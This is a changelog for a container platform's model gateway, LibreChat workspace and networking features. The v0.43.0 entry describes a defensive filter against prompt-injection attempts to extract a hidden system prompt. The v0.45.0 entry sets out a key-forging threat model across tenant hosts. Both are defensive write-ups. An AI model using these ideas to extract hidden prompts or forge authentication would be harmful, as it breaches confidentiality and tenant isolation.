  reading round-1 the instant it has the tool_call, to go execute the tool. The
  gateway then wrote `[DONE]` as a SEPARATE write — which blocks on the
  unbuffered response pipe when the client has stopped draining, so the round-1
  request never completed (no END) and the client's stream `terminated` before
  round-2. The gateway now **coalesces the final tool-turn chunk and `[DONE]`
  into a single write**, so the client receives the stream terminator in the same
  read it already does (before it stops draining) — round-1 ends cleanly and the
  client runs the tool-result round. (Direct/draining clients are unaffected;
  the post-loop no longer double-sends `[DONE]`.) Final piece of the agentic
  tool-calling chain (v0.46.3–v0.46.8). Daemon-side — existing boxes benefit
  after a workhorse roll.

## [0.46.8] - 2026-06-25

### Fixed

- **Workspace chat tool turns hung the gateway → "terminated" before the result
  round.** On a tool turn the gateway kept reading the provider after the
  `finish_reason` arrived, waiting for Gemini to close the SSE stream — but
  Gemini's OpenAI-compat doesn't reliably close a tool stream, and a LangChain
  agent client (LibreChat) abandons round-1 the instant it has the `tool_call`.
  The result: the round-1 gateway request never completed (no END), and the
  client's HTTP stream "terminated", aborting the turn before it could run the
  tool-result round. The gateway now **stops reading and emits its own `[DONE]` +
  closes immediately when a tool turn's `finish_reason` is seen**, so round-1
  completes promptly and the client proceeds to round-2. Content turns are
  unchanged (they drain fully, preserving any trailing usage chunk). This is the
  final piece of the agentic tool-calling chain (v0.46.3/4/6/7).

## [0.46.7] - 2026-06-25

### Fixed

- **Workspace chat tool calls now complete the full round-trip.** The tool-using
  workspace agent now runs on **`gemini-2.5-flash-lite`** instead of
  `gemini-flash-latest`. Gemini 2.5's thinking models require a
  `thought_signature` to be echoed back on EVERY tool-result round-trip on the
  OpenAI-compat surface (round-2 otherwise 400s: "Function call is missing a
  thought_signature"), and a LangChain/LibreChat client can't carry that
  non-standard field — so the chat fired the tool but the turn terminated before
  returning the result. `gemini-2.5-flash-lite` (non-thinking) uses standard
  function-calling that round-trips cleanly (verified: round-2 = 200). The agent,
  its model-spec, and the endpoint's model list now use the lite model; chat-only
  skill personas keep `gemini-flash-latest`. Completes the agentic tool-calling
  chain (v0.46.3 finish_reason + v0.46.4 envelope + v0.46.6 delta index). Existing
  workspace boxes need a redeploy (the agent + spec are baked at deploy).

## [0.46.6] - 2026-06-25

### Fixed

- **Workspace chat tool calls aborted after firing ("terminated") — now
  complete.** Gemini's OpenAI-compat surface streams `tool_calls` deltas that
  OMIT the `index` field and add a non-standard `extra_content`
  (`thought_signature`). A LangChain-based client (LibreChat v0.8.6) merges
  streamed tool-call deltas BY `index`; without it the stream parser throws and
  aborts the turn (`sendCompletion … terminated`) right after the tool call is
  emitted — so the tool fired but the result/summary never came back. The
  model-gateway now standardizes tool_calls deltas on the OpenAI-shaped paths:
  it injects a position-based `index` where missing and strips `extra_content`,
  so the client assembles the call, runs the tool, and the model summarizes the
  result. Completes the agentic tool-calling chain for the managed workspace
  (with v0.46.3 finish_reason + v0.46.4 envelope fixes). Daemon-side — existing
  workspace boxes benefit after a workhorse roll, no redeploy.

## [0.46.5] - 2026-06-25

### Fixed

- **Managed workspace chat can now actually use platform tools.** The LibreChat
  `librechat` recipe wired the MCP server but its default model-spec targeted the
  **custom** endpoint, which does not expose MCP tools — only LibreChat's
  **agents** endpoint does. So the chat replied with generic shell advice ("run
  `docker ps`") instead of calling `list_containers`/`create_container`/etc. The
  recipe now, when the MCP is wired, creates a tool-equipped LibreChat **agent**
  in `post_start` (all MCP tools attached, with workspace instructions) and
  `gen_modelspecs.py` emits the default "Containarium Workspace" spec on the
  `agents` endpoint referencing that agent (`/opt/lc/agent-id`). The chat now
  calls platform tools and acts on the user's boxes. Skill personas stay
  chat-only on the custom endpoint; with no MCP/agent the default falls back to
  the custom endpoint as before. (Existing workspace boxes must be redeployed to
  pick this up — the agent + spec are baked at deploy time.)

## [0.46.4] - 2026-06-25

### Fixed

- **Model-gateway streaming hung agent chats (LibreChat "Error connecting to
  server" / "Generation timed out").** On the leak-filter path (active whenever a
  system prompt is present — i.e. every agent turn), the gateway re-serialized
  streamed content into *minimal* chunks (`{choices:[{index,delta:{content}}]}`)
  that dropped the upstream envelope (`id`/`object`/`created`/`model`). Strict
  clients (LibreChat v0.8.6) reject such chunks and the stream silently hangs
  until the client's stale-job reaper fires. The gateway now captures the
  upstream envelope from the first chunk and stamps every synthesized chunk
  (held-back content, redaction note, finish/usage envelope) with the same
  `id`/`object`/`created`/`model`, so the filtered stream is byte-compatible with
  what the client expects. Leak redaction and metering are unchanged. The
  re-emitted chunks are built from typed structs (no `map[string]any`).

## [0.46.3] - 2026-06-25

### Fixed

- **Model-gateway dropped/mis-tagged tool calls on the `gemini-openai` provider
  → agent chats hung.** Gemini's OpenAI-compat surface is not OpenAI-conformant
  for tool calls: it returns `finish_reason: "stop"` even when the response
  carries a `tool_calls` delta. The gateway passed this through unchanged, so an
  agent client (e.g. a hosted LibreChat workspace) never recognized the tool
  call, and the generation hung until the client's stale-job reaper killed it
  (surfacing as "Generation timed out"). Worse, the SSE leak-filter path (active
  whenever a system prompt is present — the normal agent state) reconstructed
  chunks from `content` + `finish_reason` only and **dropped the `tool_calls`
  field entirely**. The gateway now (a) preserves `tool_calls` deltas verbatim on
  both the filtered and pass-through SSE paths (a tool call is a structured
  invocation, not a system-prompt-leak vector), and (b) normalizes
  `finish_reason` `"stop"` → `"tool_calls"` once a tool call has been seen, on
  the streaming and non-streaming OpenAI-shaped paths. Plain text turns are
  untouched. This makes agentic tool-calling work through the managed gateway.

## [0.46.2] - 2026-06-24

### Fixed

- **New boxes' jump accounts were left locked → SSH broken on UsePAM=no hosts
  (#687/#808).** #798 added the jump-account unlock to `EnsureJumpServerAccount`,
  but boxes are created through the Manager, which calls
  `CreateJumpServerAccount` — and that path never unlocked. So a new box's host
  jump account stayed `!`-locked; on a `UsePAM=no` host (the hardened jump/BYOC
  setting) sshd refuses a locked account even for public-key auth, recurring the
  "account is locked" sentinel→host SSH failure for every new box. (Benign on a
  `UsePAM=yes` host, which is why it went unnoticed on the cloud workhorse.)
  `CreateJumpServerAccount` now unlocks on both the create and already-exists
  (self-heal) paths.

## [0.46.1] - 2026-06-24

### Fixed

- **Egress via client was broken on every path (#808).** `StartEgressProxy`
  (v0.46.0) used the daemon's `proxyIP` as the relay listen address, but it was
  never wired (`NewNetworkServer` is called with `""`), so the precondition
  tripped on every call and egress-via-client failed regardless of transport.
  The gateway is now derived from the container network CIDR (its first host
  address, e.g. `10.100.0.0/24` → `10.100.0.1` — the address a box already
  reaches the daemon on), so egress works on every daemon, not just app-hosting
  ones.
- **`StartEgressProxy` resolved the wrong Incus instance name (#808).** It
  looked up the box by the bare username (`cld-abcd1234`), but Incus instances
  are named `<username>-container`, so the lookup 404'd once the gateway fix
  above let execution reach it. Now maps username → `<username>-container`
  (tolerating an already-qualified name), matching every other container RPC.

## [0.46.0] - 2026-06-24

### Added

- **Egress via client (#808).** Route a box's outbound traffic through the
  operator's workstation — so a box (e.g. a headless browser) egresses with the
  operator's IP — even when the box can't reach the operator (a NAT'd laptop).
  A box runs in its own network namespace and can't consume a host-side
  `ssh -R` listener directly (it lands in the host netns); the daemon bridges it
  in. Shipped:
  - `containarium egress-relay` (Phase 2a) — a source-restricted host-side TCP
    relay binding the bridge gateway, forwarding to an operator-reachable SOCKS
    (e.g. over Tailscale), accepting only the target box's IP.
  - `NetworkService.StartEgressProxy`/`StopEgressProxy` (proto-first) + the
    `containarium egress-via-client <box>` command (Phase 2b): starts a local
    SOCKS, opens an `ssh -R` exposing it on the box's host loopback, asks the
    daemon to bridge it into the box (source-restricted), prints the in-box
    SOCKS address, and tears down on exit. `--http` targets the cloud control
    plane (a `ctnr_` token) so it works for cloud boxes too; otherwise gRPC to a
    daemon (direct / BYOC). Validated live (box egress flipped from the host's
    IP to the operator's). Design: `docs/EGRESS-VIA-CLIENT-DESIGN.md`.

### Changed

- Bumped `github.com/mark3labs/mcp-go` 0.54.1 → 0.55.0 and
  `google.golang.org/api` 0.284.0 → 0.285.0 (dependabot).

## [0.45.1] - 2026-06-23

### Fixed

- **Model-gateway `/__gateway/status` reachable in the embedded daemon (#794).**
  The live gauge (`{inflight, completed, failed}`) added in #794 was only
  reachable in the standalone `cmd/model-gateway`: when the gateway is embedded
  in the daemon it is mounted under `/v1/model/`, so `/__gateway/status` at the
  daemon root fell through to the wake catch-all and `/v1/model/__gateway/status`
  was parsed as a provider name. The daemon now routes `/__gateway/status` and
  `/__gateway/healthz` to the gateway handler at the root so operators can
  `curl localhost:<http-port>/__gateway/status`. `/__gateway/usage` is
  intentionally not exposed there (per-tenant token counts, unauthenticated
  handler); usage continues to flow to the metrics/billing pipeline. The
  per-request START/END lifecycle logging from #794 was already working.

## [0.45.0] - 2026-06-23

### Added

- **Asymmetric (ed25519) sentinel→daemon authentication (#688).** The
  sentinel↔daemon shared secret (`CONTAINARIUM_SENTINEL_AUTH_SECRET`) is
  symmetric and deployment-wide: every daemon that must *verify* a sentinel
  request also holds the key to *forge* one. On a multi-tenant deployment a
  BYO-compute host — which only needs to accept the sentinel's keysync/certsync —
  could forge a request the shared host accepts and push attacker-controlled SSH
  keys into other tenants' boxes (`/authorized-keys/sentinel`). This adds an
  ed25519 scheme for the sentinel→daemon direction (keysync, certsync, the
  `/sentinel/peers` response): the sentinel holds the PRIVATE key
  (`CONTAINARIUM_SENTINEL_SIGNING_KEY`), every daemon gets only the PUBLIC key
  (`CONTAINARIUM_SENTINEL_PUBLIC_KEY`). A daemon can verify but cannot forge, so
  the public key is safe to distribute to any host including BYOC. The verifier
  is dual-accept (ed25519 preferred, HMAC legacy) so a mixed fleet interoperates
  during migration, and `containarium sentinel keygen` emits the keypair. Safe
  by default — with no ed25519 env set, behavior is identical to the HMAC scheme.
  Rollout is sequenced: distribute the public key to all daemons first, then set
  the signing key on the sentinel, then drop the shared secret → ed25519-only,
  no forge-capable secret on any host. The daemon→sentinel PKI bootstrap
  (`/sentinel/ca`, `/sentinel/peer-cert`) is a separate trust direction and is
  unchanged.

## [0.44.0] - 2026-06-23

### Added

- **create/list/delete container output now shows the resolved backend + pool.**
  The MCP container ops never displayed *where* a box landed, so a `backend_id`
  that matched no host (and silently fell back to the default pool) was invisible
  until a side effect — e.g. an egress-IP test — exposed it. Now `list_containers`
  and `create_container` print `Backend:`/`Pool:`, `delete_container` reports the
  backend it removed the box from (best-effort pre-fetch), and `create_container`
  emits an explicit ⚠️ warning when the box lands on a backend other than the
  one requested. Surfaces the silent-fallback footgun at the tool layer (cloud
  #685/#686).

- **`delete_route` MCP tool (unexpose).** The MCP server had `expose_port` +
  `list_routes` but no way to *remove* a route, so an agent that exposed an app
  (or hit its subdomain quota on the cloud) couldn't take one down. Adds a
  `delete_route` tool (domain → `DELETE /v1/network/routes/{domain}`, scoped to
  `routes:write`, idempotent) and the backing `Client.DeleteRoute`. Pairs with
  the cloud's `delete_route` REST verb so the in-chat workspace agent can wire
  *and* unwire HTTP. (55 tools now.)

- **Model-gateway request-lifecycle observability.** The gateway emitted only a
  single metering log on completion — and only for *non-streaming* responses —
  so for a streaming chat there was no way to tell whether a request was still
  generating, finished, or hung. Every accepted request now logs a `START` and a
  matching `END` line keyed by a monotonic request id, with status (ok/error),
  HTTP code, stream flag, duration, and token usage; a streaming response that
  ends without a usage event is flagged `warn=stream-ended-without-usage` (the
  classic "looks hung" case). A new `GET /__gateway/status` endpoint exposes the
  live gauge — `{inflight, completed, failed}` — so `inflight` stuck above zero
  with no new completions is a directly observable "hung request" signal. The
  per-usage metering log is folded into `END`; billing via the OTel sink is
  unchanged.

### Changed

- **LibreChat workspace recipe pins `gemini-flash-latest` and drops the `pro`
  pick.** The recipe offered `["gemini-2.5-flash", "gemini-2.5-pro"]`; the `pro`
  option is a reasoning model whose long pre-token think phase reads as a hung
  chat (the UI streams nothing until reasoning finishes), and a pinned
  point-version can be retired by the provider out from under us (Google has
  already decommissioned `gemini-2.0-flash`, which 404s — and a 404 on the
  streaming path hangs the client). The workspace now defaults to
  `gemini-flash-latest` (auto-tracks the current flash, so it never points at a
  retired model) for `titleModel` and every skill-persona modelSpec, and offers
  `["gemini-flash-latest", "gemini-2.5-flash"]` in the model list — keeping
  `gemini-2.5-flash` available so conversations already pinned to it don't break
  with "model not available". Only `gemini-2.5-pro` is dropped. Existing boxes
  are unaffected until redeployed; the two live workspaces were patched
  out-of-band.

### Fixed

- **Sentinel-key reconcile now absorbs unmarked / duplicate copies (#687).** The
  host-side `authorized_keys` reconcile only removed a sentinel upstream key when
  it was preceded by the sentinel marker comment. A copy seeded by an older path
  or injected manually lands *without* the marker, so the marker scan never
  reconciled it and copies accumulated across rotations. The reconcile now drops
  every line whose key material (`<type> <base64>`, comment-ignored) equals the
  current key — marked or not — so the canonical block is the sole occurrence.
  Comparing by key material also stops a comment-only difference from being
  miscounted as a rotation.

- **Jump account is unlocked on every ensure, and the unlock is verified (#687).**
  `EnsureJumpServerAccount` only unlocked the account on the create path; the
  already-exists branch fixed the shell and returned, so an account left locked
  never self-healed — and the create-path unlock swallowed its error. With
  `UsePAM no` (the hardened jump/BYOC-host setting) OpenSSH refuses a locked
  account *even for public-key auth*: the box accepts the client key but the
  sentinel→host upstream hop dies with "account is locked", surfacing as a
  confusing "authenticated with partial success" loop. The full idempotent
  account state (unlock, home perms, `.ssh`, sudoers) now runs on both paths so a
  misprovisioned account recovers on the next create/reconcile, and the unlock is
  verified by reading the shadow password field directly — treating the account
  as locked only when it starts with `!` (sshd's own check), since `passwd -S`
  reports both `!` (locked) and `*` (disabled-but-usable) as `L`.

## [0.43.2] - 2026-06-22

### Fixed

- **In-box MCP now actually works (HTTPS + token perms).** The v0.42.0
  reachability fix routed the in-box MCP over `http://core-caddy`, but the
  `mcp-server` client refuses plaintext base URLs (security guard) — so the MCP
  was reachable but rejected. core-caddy already serves the apex's **valid
  wildcard cert** and accepts a bridge client's plain TLS (its `:443`
  proxy-protocol wrapper only *requires* PROXY from the sentinel subnet), so the
  recipe now keeps `https://` for the `/etc/hosts → core-caddy` route — same
  scheme + valid TLS as an external client, only the name resolution is internal.
  Also: the in-box token is now owned by the image's `node` user (uid 1000) with
  `0600` (was world-readable `0644`) — the MCP refuses insecure token perms, and
  a root-owned `0600` would be unreadable by `node`; uid-1000-owned `0600`
  satisfies both. Verified: the real `mcp-server` lists the org's containers and
  LibreChat reports `[MCP] Initialized with … 54 tools`.

## [0.43.1] - 2026-06-22

### Fixed

- **Streaming token metering double-counted usage.** The provider emits usage
  cumulatively across multiple SSE chunks; the gateway recorded *each* usage
  event, inflating the metered total (a single turn logged twice — `out=13` then
  `out=20`). It now records usage **once**, with the final cumulative value.
  (Regression in the v0.43.0 streaming metering.)

## [0.43.0] - 2026-06-22

### Added

- **Model-gateway meters the streaming chat path (input/output tokens).**
  Previously only non-streaming JSON responses were metered; the SSE streaming
  chat (the workspace default) passed through unmetered. The gateway now
  intercepts `text/event-stream` responses — injecting
  `stream_options.include_usage` so the provider emits a final usage event — and
  records per-tenant **input and output** tokens (the streaming half of the
  metering plane). Always on, fail-open.

- **Streaming output filter — redacts system-prompt (skill persona) leakage
  (#670 layer 2).** On the streaming chat path the gateway runs a hold-back
  window over the assembled assistant text; if the model echoes a verbatim run
  of its hidden system prompt (a prompt-injection exfiltration attempt), the
  leak is caught *before* it reaches the client and replaced with a refusal.
  Default on (`CONTAINARIUM_GATEWAY_OUTPUT_FILTER=0` to disable); fail-open — any
  unrecognized stream shape passes through unfiltered rather than breaking chat.

## [0.42.0] - 2026-06-22

### Fixed

- **Workspace box can now reach the cloud API (fixes in-box MCP + skill
  live-sync).** A box on the workhorse host can't reach the public cloud apex —
  it hairpins back to the same host — so the in-box MCP (`CONTAINARIUM_SERVER_URL`)
  and the skill live-sync poll both got connection failures. The `librechat`
  recipe now resolves **core-caddy** (the host reverse proxy that already serves
  the apex vhost, reachable on the container bridge by name), adds an `/etc/hosts`
  entry mapping the apex hostname to it, and uses `http://` (core-caddy `:443`
  needs PROXY-protocol; `:80` is open and routes by `Host`). Both the MCP server
  URL and the live-sync `SKILLS_URL` use this internal route; the sync script
  self-heals the `/etc/hosts` entry each run. Falls back to the original URL when
  core-caddy isn't resolvable (standalone / non-cloud deploys reach the apex
  directly). Refs the cloud hairpin issue.

## [0.41.0] - 2026-06-22

### Added

- **LibreChat workspace skills live-sync (no redeploy needed).** Installing or
  uninstalling a skill in the Workspace panel now reflects in a running box's
  persona selector within ~60s, instead of only on the next redeploy. The recipe
  writes a `sync-skills.sh` + systemd timer that polls the cloud's
  `/v1/recipes/workspace/skills` (with the in-box MCP token), re-renders the
  modelSpecs via the now-file-based `gen_modelspecs.py`, and restarts LibreChat
  ONLY when the rendered config actually changed. The timer is armed only when
  MCP is wired (it reuses that token + server URL); without it the box keeps its
  deploy-time skills. Pairs with the cloud read endpoint (Containarium-cloud).

## [0.40.0] - 2026-06-22

### Added

- **Workspace skills are hidden personas in the chat (`skills` param).** A skill
  is no longer a separate job you dispatch — it's a hidden system prompt the chat
  runs under. Each installed skill becomes a LibreChat **model-spec** the user
  picks BY NAME in the selector; the whole conversation then runs under that
  skill's instructions, which are **never shown in the UI** (they live in
  `librechat.yaml` server-side, so they stay hidden even with the full UI
  embedded — unlike a LibreChat "agent", whose instructions are visible in the
  builder). All inference goes through the model-gateway. The skills come from
  the `skills` param (JSON `[{"name","instructions"}]`, injected by the cloud
  from the org's installed set); a default general assistant is always present.
  Multi-line `SKILL.md` prompts serialize safely (generated via python3 →
  `json.dumps` YAML scalars).

- **LibreChat workspace embeds the full UI by default (`librechat_ui` param).**
  The managed `librechat` workspace previously hid LibreChat's left nav so the
  iframe showed only the chat pane. It now embeds the **whole** LibreChat UI by
  default — nav, conversation history, the agents builder, the tools/MCP menu,
  presets — so installed MCP tools and agents are discoverable in LibreChat's own
  surface. Set `librechat_ui: chat` to keep the chat-only view (the old
  behaviour). Implemented in the in-box Caddy proxy: `full` lets `/` fall through
  to LibreChat; `chat` routes `/` to the bootstrap helper's nav-hiding shell.
  Zero-click login and the enforced model-spec are unchanged in both modes.

### Fixed

- **LibreChat workspace chat hung forever ("thinking", zero tokens).** The
  `librechat` recipe enforced a model-spec with `preset.endpoint: "agents"`, but
  LibreChat's frontend always posts chat turns to the **custom** endpoint
  (`Containarium (Gemini)`, `endpointType: custom`). With `enforce: true`,
  `buildEndpointOption.js` rejected every turn as `"Model spec mismatch"` before
  it ever reached the model; the UI swallowed the SSE error and span on
  "thinking" indefinitely (the request never hit gemini/the gateway). The spec
  now targets the custom endpoint directly and carries the assistant persona via
  `promptPrefix`, so chat turns stream normally. The recipe no longer pre-creates
  a tool-equipped agent (an `endpoint: "agents"` spec never drove the frontend, so
  the MCP tools never reached the chat anyway); the in-box MCP servers are still
  injected and togglable per-conversation, with auto-attach tracked as a
  follow-up.

## [0.39.0] - 2026-06-21

### Changed

- **Workspace agent gets a system prompt.** The pre-created `librechat` agent had
  no `instructions`, so the model inferred its whole role from its tool names and
  deflected everything else with "I can only manage containers". It now ships with
  a system prompt making it a helpful workspace assistant that *also* has the
  platform tools, set via a PATCH after create (LibreChat's agent CREATE can drop
  fields; PATCH persists `instructions` + `tools` reliably).

## [0.38.0] - 2026-06-21

### Added

- **LibreChat workspace opens straight into a tool-equipped assistant.** The
  `librechat` recipe now pre-creates a default LibreChat **agent** (gemini via the
  model-gateway + the in-box Containarium MCP tools, attached by the
  `<tool>_mcp_containarium` keys for exactly the scoped/invoke-only set) and
  enforces it as the only model-spec. So the chat opens on a working, tool-aware
  assistant instead of LibreChat's empty Agents builder — fixing the
  `agent_id is required` error — with the endpoint/model pickers hidden (curated,
  locked). (Agent + auth calls send a User-Agent; LibreChat's agents API rejects
  requests without one.)

### Changed

- **Workspace owner is the real user, not "admin".** New `auth_name` param; the
  owner login is created with that name and a username derived from the email.
  The cloud injects the deploying user's identity at deploy.
- **Chat-only embed.** The in-box helper now serves the SPA shell at `/` with an
  injected stylesheet that hides LibreChat's left nav, so the embedded iframe
  shows only the chat pane (the console's Manage drawer is the single sidebar).

## [0.37.0] - 2026-06-21

### Added

- **Zero-click iframe access for the LibreChat workspace.** The `librechat`
  recipe now fronts LibreChat with an in-box Caddy proxy (the exposed port is the
  proxy, 8080, not LibreChat's 3080) plus a tiny stdlib auth helper. The helper
  mints a single-use, 120-second handoff token (`/__mint`, reachable only in-box)
  and a `/__ws_login?t=` bootstrap that does one fresh LibreChat login and
  re-emits the session cookies as `SameSite=None; Secure` so they survive a
  cross-site iframe; the proxy rewrites LibreChat's `SameSite=Strict` cookies to
  `None` so refresh rotation keeps working embedded. `GetWorkspaceAccess` now
  supports librechat (mints via the helper; falls back to the static
  agent-workspace token), so the console can embed the workspace with no
  re-login. LibreChat's own `/login` still works through the proxy as a fallback.

## [0.36.2] - 2026-06-21

### Fixed

- **In-box MCP never connected in a LibreChat workspace.** Two bugs, both in the
  `librechat` recipe path:
  - **`mcp-server` couldn't execute in the LibreChat container.** It was built
    natively on a linux/amd64 runner with CGO enabled → a glibc-dynamic binary
    (needs `/lib64/ld-linux-x86-64.so.2`), but LibreChat's image is Alpine/musl,
    so the spawn failed with `exec: No such file or directory` and the MCP loaded
    0 tools. `mcp-server` is a pure-Go REST/gRPC client; it's now built with
    `CGO_ENABLED=0` (fully static, runs on any libc).
  - **The MCP token was unreadable.** The recipe wrote `ctn-token` as `0600`
    owned by root, but LibreChat (and the `mcp-server` it spawns) run as the
    `node` user (uid 1000) and the token is bind-mounted read-only → permission
    denied. The recipe now writes it `0644` (single-tenant box; the token is a
    scoped, revocable, least-privilege credential).

## [0.36.1] - 2026-06-21

### Fixed

- **LibreChat crash-looped when the MCP was injected.** The `librechat` recipe
  wrote an `mcpServers.containarium` block with only `command` + `env`, but
  LibreChat's config schema requires the stdio MCP variant to carry `type: stdio`
  and an `args` array. Without them the discriminated union fell through to the
  URL-based variants and validation failed (`ZodError: args/url Required`), so
  LibreChat exited on every boot and the box served 502. The block now emits
  `type: stdio` and `args: []`. (Existing boxes need a redeploy or a one-line
  config patch; new boxes are correct.)

## [0.36.0] - 2026-06-21

### Added

- **LibreChat workspace can run the Containarium MCP (#758).** The `librechat`
  recipe gains optional `mcp_server_url` + `mcp_token` params: when both are set,
  post_start installs the `mcp-server` binary (stdio) and wires it into
  LibreChat's `mcpServers`, so the chat agent can operate the platform from the
  conversation (list / deploy boxes, expose ports, run skills). The token is the
  only credential in the box; scope enforcement is server-side. Empty params →
  no MCP (the self-hosted default). Pairs with the cloud's scoped-token mint.

## [0.35.0] - 2026-06-21

### Added

- **LibreChat command-workspace recipe (#755).** A new `librechat` recipe
  packages LibreChat + MongoDB in a box, wired to the managed model-gateway: the
  chat endpoint takes its key from the seeded gateway token (no real provider key
  in the box), users switch among curated models but cannot supply their own key,
  the admin is created from params, and self-registration is then locked.
  `containarium recipe deploy librechat …`.
- **Generic `code-review` agent skill (#756).** The first does-real-work skill in
  the OSS catalog — domain-agnostic, returns a structured JSON review
  (file / line / severity / issue / suggestion). Plus
  `docs/demos/agent-box-gateway-demo.sh`, a recordable CLI demo of the
  isolated-box + model-gateway flow.

### Changed

- **Model-gateway: OpenAI-compatible Gemini provider (#755).** New
  `gemini-openai` provider brokers Gemini via Google's OpenAI-compatible surface
  (`/v1beta/openai`, Bearer auth), so OpenAI-compatible clients (LibreChat /
  LiteLLM) can route through the gateway. Backed by the same `GEMINI_API_KEY`.
- **Recipes can opt into the managed gateway (#755).** New
  `Recipe.model_gateway_provider`: when set and the daemon brokers that provider,
  the daemon mints a scoped, revocable token and seeds
  `CONTAINARIUM_MODEL_GATEWAY_URL` / `_TOKEN` into the recipe's post_start — so a
  recipe app uses the platform key (metered, never in the box). Inert on a
  keyless self-hosted daemon.

## [0.34.0] - 2026-06-20

### Security

- **Agent-skill box: default-deny egress for every box (#750).** `RunAgentSkill`
  now installs a network policy for **every** provisioned box, including leaf
  skills (`allowed_peers: []`) in direct mode — previously such a box got no
  policy at all, so under ENFORCE it had no eBPF program and unrestricted egress.
  A leaf box's egress is now just the provider domains (+ operator CIDRs), with
  metadata and intra-tenant denied. (Behaviour is observe-only until ENFORCE is
  armed, as before; this ensures the box is actually covered once it is.)
- **Agent-skill box: pin the engine to the gateway provider (#748).** When the
  daemon serves a model-gateway it now sets `CONTAINARIUM_AGENT_ENGINE` to the
  engine matching the gateway's provider (anthropic→claude, gemini→gemini,
  openai→codex) on the in-box exec. Without this, a gemini/openai gateway run
  fell back to the default claude engine and failed (`Not logged in`) because the
  default engine reads the wrong gateway env vars.

### Changed

- **Release bundle verifies it ships every engine (#748).** `make
  bundle-agent-runtime` (and the release workflow) now runs
  `scripts/verify-agent-runtime-bundle.sh`, which fails the build unless the
  packaged `agent-runtime-bundle` contains a compiled `dist/engines/<name>.js`
  for every `src/engines/<name>.ts` **and** declares each runtime SDK
  (`@google/genai`, etc.) as a non-dev dependency. This prevents the silent
  engine-drop that left the gemini engine out of v0.33.0 (the tag predated the
  engine merge) — a future cut can no longer ship a bundle missing an engine.

### Added

- **Post-hoc container attribution endpoint (#746).** New
  `SetContainerAttribution` RPC (`POST /v1/containers/{name}/attribution`) merges
  labels onto an EXISTING container's config (merge, not replace — labels not
  named are left intact). The daemon stamps cloud attribution
  (`cloud_org_id` / `cloud_container_id` / `managed_by`) only at create today;
  this lets the hosted control plane stamp them after the fact, which its adopt
  flow (cloud #539) needs to bring a host's pre-existing (orphan) container under
  org management. Backed by `manager.AddLabel` (writes under
  `user.containarium.label.`); rejects core containers; 404 when the name
  doesn't resolve. Cloud→daemon plumbing (like `/authorized-keys/sentinel`) — no
  CLI verb. Typed clients gain `SetContainerAttribution` (gRPC + HTTP, the latter
  mapping a 404 to `Unimplemented` for old daemons).
- **Skill-box egress pinned to the model-gateway (#674).** When the daemon serves
  the model-gateway, a skill box's eBPF egress policy now allows only the gateway
  host (the LXC bridge gateway — also the daemon API + DNS) plus its allowed
  peers, and the direct provider domains (`api.anthropic.com`, …) are **dropped**
  — so a box can't bypass the gateway to reach a provider with a key it doesn't
  hold. Key-custody becomes enforced, not just convention. Pinning applies even
  to a skill with no `allowed_peers`. Observe-only by default (LOG_ONLY); it
  blocks only once eBPF enforcement is armed (`CONTAINARIUM_AGENT_NETWORK_POLICY_ENFORCE=1`).
  Direct mode (no gateway) is unchanged — provider domains are served as before.

- **Pull-based agent run-queue + poll-mode workers (#674).** An orthogonal
  delivery model to push: a producer `EnqueueAgentTask`s; long-lived worker
  boxes `LeaseAgentTask` (SQS-style visibility-timeout lease → at-most-one
  active worker per task, redelivery on expiry, stale-token completion
  rejected), run locally, and `CompleteAgentTask`. The queue core
  (`internal/server/agent_task_queue.go`) is an in-memory, lock-guarded FIFO
  with an injectable clock (unit-tested, race-clean). New CLI `containarium
  agent enqueue` (producer) and `StartAgentWorker` which provisions/reuses a
  skill box and mints a **queue credential** — a JWT scoped to `agents:run`
  only, separate from the skill's in-box token. The `agent-runtime` gains a
  `poll` mode (`CONTAINARIUM_AGENT_MODE=poll`): lease → run → complete in a
  loop, outbound-only, reusing the A2A `runTask`. Ships alongside the
  model-gateway design note (`docs/AGENT-MODEL-GATEWAY-DESIGN.md`).
- **Model-gateway usage → metering/billing pipeline (#674).** The gateway gains a
  pluggable `UsageSink` (kept free of an OTel dependency); the daemon wires an
  OTLP sink that emits per-tenant/skill/provider/model token counters
  (`model_gateway.calls`, `.input_tokens`, `.output_tokens`, `.cached_tokens`)
  through the existing metrics pipeline (→ VictoriaMetrics → dashboards/billing),
  on top of the in-memory `/__gateway/usage` readout. So model-call usage is now
  durable + aggregatable per tenant, not just a live snapshot. Uses the global
  meter — a no-op when monitoring is off, so it's always safe to wire; a nil sink
  (standalone) keeps the in-memory meter working.
- **Daemon-served model-gateway for skill boxes (#674, productionizing #737).**
  When the daemon holds a provider API key (`ANTHROPIC_API_KEY` / `OPENAI_API_KEY`
  / `GEMINI_API_KEY` — `GOOGLE_API_KEY` also works for Gemini), it now serves the
  model-gateway at `/v1/model/` and provisions every skill box to route its model
  calls through it: `provisionSkillBox` mints a short-lived, per-skill **gateway
  token** and seeds the box's SDK base-URL env (`gateway.env`, resolving the
  host from the box's default route in-box), which the in-box runtime sources
  before launch. The real provider key never enters a box, and every call is
  metered per tenant/skill. It's an **env change, not a code change** — the
  agent-runtime engines already honor these vars (Claude/OpenAI base-URL;
  Gemini via `CONTAINARIUM_MODEL_GATEWAY_URL`). Inert when no provider key is
  set — boxes run in direct mode (the OSS/self-hosted default). The `/v1/model/`
  mount is unauthenticated by the platform JWT middleware; it verifies the box's
  scoped gateway token itself.

### Fixed

- **`pool join` no longer drops a host's existing daemon flags (#702).** It used
  to reset the daemon `ExecStart` to a minimal command (`--rest
  --jwt-secret-file` + `--pool`), silently dropping any extra flags
  (e.g. `--app-hosting`, `--network-subnet <cidr>`) on the next restart — the
  worst case being a bring-your-own-compute host already running workloads on a
  custom bridge. `pool join` now reads the effective `ExecStart` (`systemctl
  show`), preserves those flags, re-sets only the managed `--pool` /
  `--base-domain` (idempotent on re-run), and warns + falls back to the minimal
  baseline when it can't read an existing unit. New repeatable `--daemon-flag`
  passes extra daemon flags through explicitly (preserve override / fresh-host
  use).

### Added

- **`pool join --region auto` — latency-based sentinel selection (#699).** A host
  joining a multi-region pool can now pass several candidate sentinels
  (`--sentinel region=host:port`, repeatable) and `--region auto`; the host
  probes each (median of TCP-connect RTTs) and self-selects the closest before
  writing the tunnel unit — latency can only be measured from the host, not the
  control plane. Fallbacks are explicit: one candidate skips probing, a
  candidate that fails to probe is excluded, and all-failed errors (never
  silently picks none). `--region <name>` picks a labeled candidate; a single
  `--sentinel` is unchanged (back-compatible). New `containarium pool regions
  --probe` prints the region/RTT table without joining. Pairs with the control
  plane returning the candidate list (cloud #538).
